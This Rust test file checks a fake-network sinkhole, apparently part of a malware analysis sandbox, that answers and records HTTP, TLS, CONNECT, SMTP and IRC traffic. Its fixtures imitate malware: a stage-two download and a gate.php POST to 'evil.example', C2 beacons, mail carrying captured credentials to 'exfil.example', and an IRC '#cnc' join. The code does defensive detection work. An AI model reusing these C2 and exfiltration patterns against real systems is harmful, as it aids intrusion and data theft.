//! Catch-all TCP: HTTP, TLS with SNI, CONNECT tunnels, SMTP (with STARTTLS), generic and IRC
//! recording, per-name destination mapping.

mod common;

use std::net::SocketAddr;
use std::sync::Arc;
use std::time::Duration;

use base64::Engine;
use common::*;
use rsh_base::CapturedSecret;
use rsh_fakenet::dns::wire::{Builder, Name, Question, class, rtype};
use rsh_fakenet::http::{HttpResponseSpec, HttpRule};
use rsh_fakenet::{
    Answer, ArtifactKind, FakeNetEvent, HeaderSpec, IdleService, Payload, PortBehaviour, PortRange,
    PortRule, Protocol, SinkAddressing, StaticResolver,
};
use rustls::pki_types::pem::PemObject;
use rustls::pki_types::{CertificateDer, ServerName};
use tokio::io::{AsyncReadExt, AsyncWriteExt, DuplexStream};
use tokio::net::TcpStream;

#[allow(deprecated)]
fn tls_client(ca_pem: &str) -> tokio_rustls::TlsConnector {
    let mut roots = rustls::RootCertStore::empty();
    roots
        .add(CertificateDer::from_pem_slice(ca_pem.as_bytes()).unwrap())
        .unwrap();
    let config = rustls::ClientConfig::builder_with_provider(Arc::new(
        rustls::crypto::ring::default_provider(),
    ))
    .with_safe_default_protocol_versions()
    .unwrap()
    .with_root_certificates(roots)
    .with_no_client_auth();
    tokio_rustls::TlsConnector::from(Arc::new(config))
}

fn http_config() -> rsh_fakenet::FakeNetConfig {
    let mut cfg = base_config();
    cfg.http.server_header = Some("TestServer".into());
    cfg.http.rules = vec![HttpRule {
        path_suffixes: vec![".exe".into()],
        response: HttpResponseSpec {
            status: 200,
            reason: "OK".into(),
            headers: vec![HeaderSpec {
                name: "Content-Type".into(),
                value: "application/octet-stream".into(),
            }],
            body: Payload::Base64 {
                base64: "TVqQAA==".into(),
            },
        },
        ..HttpRule::default()
    }];
    cfg
}

#[tokio::test]
async fn http_requests_are_answered_and_recorded() {
    let h = start(http_config(), StaticResolver::new(), Arc::default()).await;
    let mut s = TcpStream::connect(h.handle.bound().tcp[0]).await.unwrap();
    s.write_all(b"GET /dl/stage2.exe HTTP/1.1\r\nHost: evil.example\r\nUser-Agent: implant/1.0\r\nCookie: id=1\r\n\r\n")
        .await
        .unwrap();
    let (head, body) = read_http_response(&mut s).await;
    assert!(head.starts_with("HTTP/1.1 200 OK\r\n"), "{head}");
    assert!(head.contains("Server: TestServer\r\n"));
    assert!(head.contains("Content-Type: application/octet-stream\r\n"));
    assert_eq!(body, b"MZ\x90\x00");

    // Keep-alive: a POST with a body on the same connection.
    s.write_all(
        b"POST /gate.php HTTP/1.1\r\nHost: evil.example\r\nContent-Length: 11\r\n\r\nhostname=pc",
    )
    .await
    .unwrap();
    let (head, body) = read_http_response(&mut s).await;
    assert!(head.starts_with("HTTP/1.1 200 OK"));
    assert!(head.contains("Content-Type: text/html"));
    assert!(!body.is_empty());
    drop(s);

    let events = wait_for(&h.observer, |ev| {
        ev.iter()
            .filter(|e| e.as_verdict().is_some_and(|v| v.protocol == Protocol::Http))
            .count()
            >= 2
    })
    .await;
    let reqs: Vec<_> = events
        .iter()
        .filter_map(|e| match e {
            FakeNetEvent::HttpRequest { request, .. } => Some(request),
            _ => None,
        })
        .collect();
    assert_eq!(reqs[0].method, "GET");
    assert_eq!(reqs[0].host.as_deref(), Some("evil.example"));
    assert!(
        reqs[0]
            .head_raw
            .starts_with(b"GET /dl/stage2.exe HTTP/1.1\r\n")
    );
    assert!(
        reqs[0]
            .headers
            .iter()
            .any(|(n, v)| n == "User-Agent" && v == "implant/1.0")
    );
    assert_eq!(reqs[1].body.as_ref().unwrap().preview, "hostname=pc");
    let verdicts: Vec<_> = events.iter().filter_map(FakeNetEvent::as_verdict).collect();
    assert!(verdicts
        .iter()
        .any(|v| v.summary == "GET evil.example/dl/stage2.exe" && v.answer == Answer::Sinkholed));
    let uploads: Vec<_> = h
        .artifacts
        .all()
        .into_iter()
        .filter(|a| matches!(a.kind, ArtifactKind::HttpRequestBody { .. }))
        .collect();
    assert_eq!(uploads.len(), 1);
    assert_eq!(uploads[0].bytes.as_ref(), b"hostname=pc");
    h.handle.shutdown().await;
}

#[tokio::test]
async fn malformed_http_gets_400_and_anomaly() {
    let h = start(http_config(), StaticResolver::new(), Arc::default()).await;
    let mut s = TcpStream::connect(h.handle.bound().tcp[0]).await.unwrap();
    s.write_all(b"GET \x00\x01 junk\r\n\x7f\r\n\r\n")
        .await
        .unwrap();
    let (head, _) = read_http_response(&mut s).await;
    assert!(head.starts_with("HTTP/1.1 400 "), "{head}");
    let events = wait_for(&h.observer, |ev| {
        ev.iter().any(|e| matches!(e, FakeNetEvent::Anomaly { .. }))
    })
    .await;
    assert!(events.iter().any(|e| matches!(
        e,
        FakeNetEvent::HttpRequest { request, .. } if request.malformed.is_some()
            && request.head_raw.starts_with(b"GET \x00\x01")
    )));
    h.handle.shutdown().await;
}

#[tokio::test]
async fn tls_with_sni_gets_a_certificate_for_that_name() {
    let h = start(http_config(), StaticResolver::new(), Arc::default()).await;
    let ca = h.handle.ca_cert_pem().unwrap();
    let connector = tls_client(&ca);
    for name in ["c2.evil.example", "update.other.example"] {
        let tcp = TcpStream::connect(h.handle.bound().tcp[0]).await.unwrap();
        // The client verifies the chain against the sink CA and the name: success proves the
        // leaf was issued on the fly for exactly this SNI.
        let mut tls = connector
            .connect(ServerName::try_from(name.to_owned()).unwrap(), tcp)
            .await
            .expect("handshake with sink CA");
        tls.write_all(format!("GET /x.exe HTTP/1.1\r\nHost: {name}\r\n\r\n").as_bytes())
            .await
            .unwrap();
        let (head, body) = read_http_response(&mut tls).await;
        assert!(head.starts_with("HTTP/1.1 200 OK"));
        assert_eq!(body, b"MZ\x90\x00");
    }
    let events = wait_for(&h.observer, |ev| {
        ev.iter()
            .filter(|e| {
                e.as_verdict()
                    .is_some_and(|v| v.protocol == Protocol::Http && v.ctx.tls)
            })
            .count()
            >= 2
    })
    .await;
    let hellos: Vec<_> = events
        .iter()
        .filter_map(|e| match e {
            FakeNetEvent::ClientHello {
                sni,
                records,
                incomplete,
                ..
            } => Some((sni.clone(), records.clone(), *incomplete)),
            _ => None,
        })
        .collect();
    assert_eq!(hellos.len(), 2);
    assert_eq!(hellos[0].0.as_deref(), Some("c2.evil.example"));
    assert_eq!(hellos[0].1[0], 0x16, "raw ClientHello record kept");
    assert!(!hellos[0].2);
    let v = events
        .iter()
        .filter_map(FakeNetEvent::as_verdict)
        .find(|v| v.ctx.tls && v.protocol == Protocol::Http)
        .unwrap();
    assert_eq!(v.ctx.destination_name.as_deref(), Some("c2.evil.example"));
    h.handle.shutdown().await;
}

#[tokio::test]
async fn tls_handshake_failure_is_recorded() {
    let h = start(http_config(), StaticResolver::new(), Arc::default()).await;
    // A client that does not trust the sink CA aborts the handshake.
    let other_ca = {
        let env: Arc<dyn rsh_base::Env> = Arc::new(rsh_base::TestEnv::default());
        rsh_fakenet::SinkTls::new(rsh_fakenet::TlsConfig::default(), env)
            .unwrap()
            .ca()
            .cert_pem()
            .to_owned()
    };
    let tcp = TcpStream::connect(h.handle.bound().tcp[0]).await.unwrap();
    let res = tls_client(&other_ca)
        .connect(ServerName::try_from("pinned.example").unwrap(), tcp)
        .await;
    assert!(res.is_err());
    let events = wait_for(&h.observer, |ev| {
        ev.iter()
            .any(|e| e.as_verdict().is_some_and(|v| v.protocol == Protocol::Tls))
    })
    .await;
    let v = events
        .iter()
        .filter_map(FakeNetEvent::as_verdict)
        .find(|v| v.protocol == Protocol::Tls)
        .unwrap();
    assert_eq!(v.ctx.destination_name.as_deref(), Some("pinned.example"));
    assert!(events.iter().any(|e| matches!(
        e,
        FakeNetEvent::Anomaly {
            kind: rsh_fakenet::AnomalyKind::TlsHandshakeFailed,
            ..
        }
    )));
    h.handle.shutdown().await;
}

#[tokio::test]
async fn connect_tunnel_then_tls_inside() {
    let h = start(http_config(), StaticResolver::new(), Arc::default()).await;
    let ca = h.handle.ca_cert_pem().unwrap();
    let mut tcp = TcpStream::connect(h.handle.bound().tcp[0]).await.unwrap();
    tcp.write_all(
        b"CONNECT c2.tunnel.example:8443 HTTP/1.1\r\nHost: c2.tunnel.example:8443\r\n\r\n",
    )
    .await
    .unwrap();
    let mut buf = [0u8; 39];
    tcp.read_exact(&mut buf).await.unwrap();
    assert_eq!(&buf, b"HTTP/1.1 200 Connection established\r\n\r\n");
    let mut tls = tls_client(&ca)
        .connect(ServerName::try_from("c2.tunnel.example").unwrap(), tcp)
        .await
        .unwrap();
    tls.write_all(b"GET /beacon HTTP/1.1\r\nHost: c2.tunnel.example\r\n\r\n")
        .await
        .unwrap();
    let (head, _) = read_http_response(&mut tls).await;
    assert!(head.starts_with("HTTP/1.1 200"));
    let events = wait_for(&h.observer, |ev| {
        ev.iter().any(|e| {
            e.as_verdict()
                .is_some_and(|v| v.summary.starts_with("GET c2.tunnel.example/beacon"))
        })
    })
    .await;
    let v = events
        .iter()
        .filter_map(FakeNetEvent::as_verdict)
        .find(|v| v.summary.starts_with("GET c2.tunnel.example/beacon"))
        .unwrap();
    assert!(v.ctx.tls);
    assert_eq!(v.ctx.destination_port, 8443);
    h.handle.shutdown().await;
}

fn smtp_config() -> rsh_fakenet::FakeNetConfig {
    let mut cfg = base_config();
    cfg.tcp.rules = vec![PortRule {
        ports: vec![PortRange::single(25), PortRange::single(587)],
        behaviour: PortBehaviour {
            idle: IdleService::Smtp,
            server_first: true,
            ..PortBehaviour::default()
        },
    }];
    cfg.smtp.hostname = "mx.sink.example".into();
    cfg
}

struct Lines<IO> {
    io: IO,
    buf: Vec<u8>,
}

impl<IO: AsyncReadExt + AsyncWriteExt + Unpin> Lines<IO> {
    async fn line(&mut self) -> String {
        loop {
            if let Some(p) = self.buf.iter().position(|&b| b == b'\n') {
                let l: Vec<u8> = self.buf.drain(..=p).collect();
                return String::from_utf8_lossy(&l).trim_end().to_owned();
            }
            let mut chunk = [0u8; 1024];
            let n = tokio::time::timeout(Duration::from_secs(5), self.io.read(&mut chunk))
                .await
                .expect("smtp reply")
                .unwrap();
            assert!(n > 0, "closed");
            self.buf.extend_from_slice(&chunk[..n]);
        }
    }

    /// Reads a (possibly multi-line) reply and returns its last line.
    async fn reply(&mut self) -> String {
        loop {
            let l = self.line().await;
            if l.as_bytes().get(3) != Some(&b'-') {
                return l;
            }
        }
    }

    async fn cmd(&mut self, c: &str) -> String {
        self.io
            .write_all(format!("{c}\r\n").as_bytes())
            .await
            .unwrap();
        self.reply().await
    }
}

/// Hands a duplex stream to the dispatcher as if a twin had connected to `port`.
fn spawn_on_port(h: &'static Harness, port: u16) -> DuplexStream {
    let (client, server) = tokio::io::duplex(1 << 16);
    tokio::spawn(h.handle.serve_tcp(
        Box::new(server),
        "10.9.0.2:40000".parse().unwrap(),
        SocketAddr::new("10.66.0.1".parse().unwrap(), port),
    ));
    client
}

/// The harness is leaked so that `serve_tcp` futures borrowing it can be spawned.
async fn leaked_harness(cfg: rsh_fakenet::FakeNetConfig) -> &'static Harness {
    Box::leak(Box::new(
        start(cfg, StaticResolver::new(), Arc::default()).await,
    ))
}

#[tokio::test]
async fn smtp_sink_accepts_stores_and_captures_auth() {
    let h = leaked_harness(smtp_config()).await;
    h.sessions
        .register("10.9.0.2".parse().unwrap(), tag("dcy_mail", "ses_1"));
    let mut c = Lines {
        io: spawn_on_port(h, 25),
        buf: Vec::new(),
    };
    assert!(c.reply().await.starts_with("220 mx.sink.example"));
    let ehlo = c.cmd("EHLO bot.local").await;
    assert!(ehlo.starts_with("250 "));
    let plain =
        base64::engine::general_purpose::STANDARD.encode(b"\0victim@corp.example\0Winter2026!");
    assert!(
        c.cmd(&format!("AUTH PLAIN {plain}"))
            .await
            .starts_with("235")
    );
    assert!(
        c.cmd("MAIL FROM:<victim@corp.example>")
            .await
            .starts_with("250")
    );
    assert!(
        c.cmd("RCPT TO:<drop@exfil.example>")
            .await
            .starts_with("250")
    );
    assert!(
        c.cmd("RCPT TO:<second@exfil.example>")
            .await
            .starts_with("250")
    );
    assert!(c.cmd("DATA").await.starts_with("354"));
    let queued = c
        .cmd("Subject: loot\r\n\r\n..leading dot\r\nbody\r\n.")
        .await;
    assert!(queued.starts_with("250 2.0.0 OK queued as "), "{queued}");
    assert!(c.cmd("QUIT").await.starts_with("221"));

    let events = wait_for(&h.observer, |ev| {
        ev.iter()
            .any(|e| e.as_verdict().is_some_and(|v| v.mail.is_some()))
    })
    .await;
    let mail_v = events
        .iter()
        .filter_map(FakeNetEvent::as_verdict)
        .find(|v| v.mail.is_some())
        .unwrap();
    let env = mail_v.mail.as_ref().unwrap();
    assert_eq!(env.mail_from, "victim@corp.example");
    assert_eq!(
        env.rcpt_to,
        vec!["drop@exfil.example", "second@exfil.example"]
    );
    assert_eq!(env.helo.as_deref(), Some("bot.local"));
    assert_eq!(env.auth_user.as_deref(), Some("victim@corp.example"));
    assert!(!env.tls);
    assert_eq!(mail_v.ctx.session.as_ref().unwrap().session_id, "ses_1");
    let stored = h
        .artifacts
        .get(&env.sha256)
        .expect("message stored by hash");
    assert_eq!(
        stored.bytes.as_ref(),
        b"Subject: loot\r\n\r\n.leading dot\r\nbody\r\n"
    );
    let cred = events
        .iter()
        .find_map(|e| match e {
            FakeNetEvent::Credential { credential, .. } => Some(credential),
            _ => None,
        })
        .unwrap();
    assert_eq!(cred.username.as_deref(), Some("victim@corp.example"));
    assert_eq!(
        cred.secret,
        CapturedSecret::Plaintext {
            password: "Winter2026!".into()
        }
    );
}

#[tokio::test]
async fn smtp_starttls_upgrades_and_marks_mail() {
    let h = leaked_harness(smtp_config()).await;
    let ca = h.handle.ca_cert_pem().unwrap();
    let mut c = Lines {
        io: spawn_on_port(h, 587),
        buf: Vec::new(),
    };
    c.reply().await;
    c.io.write_all(b"EHLO bot\r\n").await.unwrap();
    let mut saw_starttls = false;
    loop {
        let l = c.line().await;
        saw_starttls |= l.ends_with("STARTTLS");
        if l.as_bytes().get(3) == Some(&b' ') {
            break;
        }
    }
    assert!(saw_starttls);
    assert!(c.cmd("STARTTLS").await.starts_with("220"));
    let tls = tls_client(&ca)
        .connect(ServerName::try_from("smtp.exfil.example").unwrap(), c.io)
        .await
        .expect("STARTTLS handshake");
    let mut c = Lines {
        io: tls,
        buf: Vec::new(),
    };
    c.io.write_all(b"EHLO bot\r\n").await.unwrap();
    loop {
        let l = c.line().await;
        assert!(!l.ends_with("STARTTLS"), "STARTTLS not offered twice");
        if l.as_bytes().get(3) == Some(&b' ') {
            break;
        }
    }
    assert!(c.cmd("MAIL FROM:<a@b>").await.starts_with("250"));
    assert!(c.cmd("RCPT TO:<c@d>").await.starts_with("250"));
    assert!(c.cmd("DATA").await.starts_with("354"));
    assert!(c.cmd("hi\r\n.").await.starts_with("250"));
    let _ = c.cmd("QUIT").await;
    let events = wait_for(&h.observer, |ev| {
        ev.iter()
            .any(|e| e.as_verdict().is_some_and(|v| v.mail.is_some()))
    })
    .await;
    let v = events
        .iter()
        .filter_map(FakeNetEvent::as_verdict)
        .find(|v| v.mail.is_some())
        .unwrap();
    assert!(v.mail.as_ref().unwrap().tls);
    assert_eq!(
        v.ctx.destination_name.as_deref(),
        Some("smtp.exfil.example")
    );
}

#[tokio::test]
async fn generic_banner_and_irc_are_recorded() {
    let mut cfg = base_config();
    cfg.tcp.default_behaviour = PortBehaviour {
        banner: Some(Payload::Text("READY\r\n".into())),
        ..PortBehaviour::default()
    };
    let h = start(cfg, StaticResolver::new(), Arc::default()).await;

    // Silent client: the banner arrives after the sniff timeout.
    let mut s = TcpStream::connect(h.handle.bound().tcp[0]).await.unwrap();
    let mut banner = [0u8; 7];
    tokio::time::timeout(Duration::from_secs(3), s.read_exact(&mut banner))
        .await
        .unwrap()
        .unwrap();
    assert_eq!(&banner, b"READY\r\n");
    s.write_all(b"\x01\x02beacon id=42").await.unwrap();
    s.shutdown().await.unwrap();
    drop(s);

    // IRC registration is classified and recorded.
    let mut irc = TcpStream::connect(h.handle.bound().tcp[0]).await.unwrap();
    irc.write_all(b"NICK bot123\r\nUSER bot 0 * :bot\r\nJOIN #cnc\r\n")
        .await
        .unwrap();
    irc.shutdown().await.unwrap();

    let events = wait_for(&h.observer, |ev| {
        let vs: Vec<_> = ev.iter().filter_map(FakeNetEvent::as_verdict).collect();
        vs.iter()
            .any(|v| v.protocol == Protocol::Generic && v.payload.is_some())
            && vs.iter().any(|v| v.protocol == Protocol::Irc)
    })
    .await;
    let generic = events
        .iter()
        .filter_map(FakeNetEvent::as_verdict)
        .find(|v| v.protocol == Protocol::Generic && v.payload.is_some())
        .unwrap();
    assert_eq!(generic.answer, Answer::Recorded);
    assert_eq!(
        generic.payload.as_ref().unwrap().preview,
        "\\x01\\x02beacon id=42"
    );
    assert!(generic.notes.contains(&"banner sent".to_owned()));
    let irc_v = events
        .iter()
        .filter_map(FakeNetEvent::as_verdict)
        .find(|v| v.protocol == Protocol::Irc)
        .unwrap();
    assert!(
        irc_v
            .payload
            .as_ref()
            .unwrap()
            .preview
            .contains("JOIN #cnc")
    );
    assert!(events.iter().any(|e| matches!(
        e,
        FakeNetEvent::ClientBanner { protocol: Protocol::Irc, bytes, .. } if bytes.starts_with(b"NICK bot123")
    )));
    h.handle.shutdown().await;
}

#[tokio::test]
async fn per_name_sink_reveals_raw_tcp_destination() {
    let mut cfg = base_config();
    cfg.dns.sink = SinkAddressing::PerName {
        v4_pool: "127.77.0.0/24".parse().unwrap(),
        v6_pool: None,
        max_names: 100,
    };
    let h = leaked_harness(cfg).await;
    let mut b = Builder::new(7, 0x0100);
    b.question(&Question {
        name: Name::parse("raw-c2.example").unwrap(),
        qtype: rtype::A,
        qclass: class::IN,
    });
    let sock = tokio::net::UdpSocket::bind((LOCALHOST, 0)).await.unwrap();
    sock.send_to(&b.finish(), h.handle.bound().dns_udp[0])
        .await
        .unwrap();
    let mut buf = [0u8; 512];
    let (n, _) = sock.recv_from(&mut buf).await.unwrap();
    let ip = std::net::Ipv4Addr::new(buf[n - 4], buf[n - 3], buf[n - 2], buf[n - 1]);
    assert_eq!(ip, std::net::Ipv4Addr::new(127, 77, 0, 1));
    assert_eq!(
        h.handle.name_for_address(ip.into()).as_deref(),
        Some("raw-c2.example")
    );

    // A connection redirected to that sink address (here handed over directly).
    let (mut client, server) = tokio::io::duplex(4096);
    let task = tokio::spawn(h.handle.serve_tcp(
        Box::new(server),
        "10.9.0.3:5555".parse().unwrap(),
        SocketAddr::new(ip.into(), 4444),
    ));
    client.write_all(b"\xde\xad\xbe\xef").await.unwrap();
    client.shutdown().await.unwrap();
    drop(client);
    task.await.unwrap();
    let v = h
        .observer
        .verdicts()
        .into_iter()
        .find(|v| v.ctx.destination_port == 4444)
        .unwrap();
    assert_eq!(v.ctx.destination_name.as_deref(), Some("raw-c2.example"));
    assert_eq!(v.payload.as_ref().unwrap().size, 4);
}
